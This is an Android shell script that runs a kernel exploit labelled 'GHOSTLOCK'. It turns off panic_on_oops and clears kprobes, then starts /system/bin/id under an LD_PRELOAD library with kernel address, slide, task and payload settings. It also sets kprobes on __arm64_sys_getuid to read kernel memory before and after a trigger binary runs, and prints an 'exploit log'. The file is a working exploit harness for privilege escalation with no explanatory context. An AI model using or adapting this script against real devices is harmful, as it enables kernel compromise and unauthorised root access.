#!/system/bin/sh
# usage: tb_off.sh <ZLOCK> <ZP> <ZC> <ZTASK> <OFF>
ZL=$1; ZP=$2; ZC=$3; ZT=$4; OFF=$5
T=/sys/kernel/tracing
cd $T || exit 1
echo 0 > /proc/sys/kernel/panic_on_oops 2>/dev/null
[ -e events/kprobes/enable ] && echo 0 > events/kprobes/enable 2>/dev/null
for d in events/kprobes/*; do [ -d "$d" ] && echo 0 > "$d/enable" 2>/dev/null; done
sleep 0.8
echo > kprobe_events || { echo clear_failed; exit 1; }
cd /data/local/tmp
nohup env GHOSTLOCK_NOKALLSYMS=1 GHOSTLOCK_SLIDE_ONLY=1 GHOSTLOCK_SLIDE=1000 \
    GHOSTLOCK_OFF=$OFF GHOSTLOCK_PAYLOAD=1 \
    GHOSTLOCK_LOCK=$ZL GHOSTLOCK_P=$ZP GHOSTLOCK_C=$ZC GHOSTLOCK_TASK=$ZT \
    LD_PRELOAD=/data/local/tmp/preload.so /system/bin/id \
    </dev/null >/dev/null 2>&1 &
sleep 2
echo "=== scratch before ==="
cd $T
echo "p:rd __arm64_sys_getuid c=@$ZC:u64 p=@$ZP:u64 l=@$ZL:u64" > kprobe_events
echo 1 > events/kprobes/rd/enable
echo 1 > tracing_on
echo > trace
/data/local/tmp/trig
sleep 0.3
echo 0 > tracing_on
grep rd: $T/trace | head -1
echo "=== exploit log ==="
tail -5 $(ls -t /sdcard/Download/log_*.txt 2>/dev/null | head -1) 2>/dev/null
echo "=== scratch after ==="
echo > trace
/data/local/tmp/trig
sleep 0.3
echo 0 > tracing_on
grep rd: $T/trace | head -1
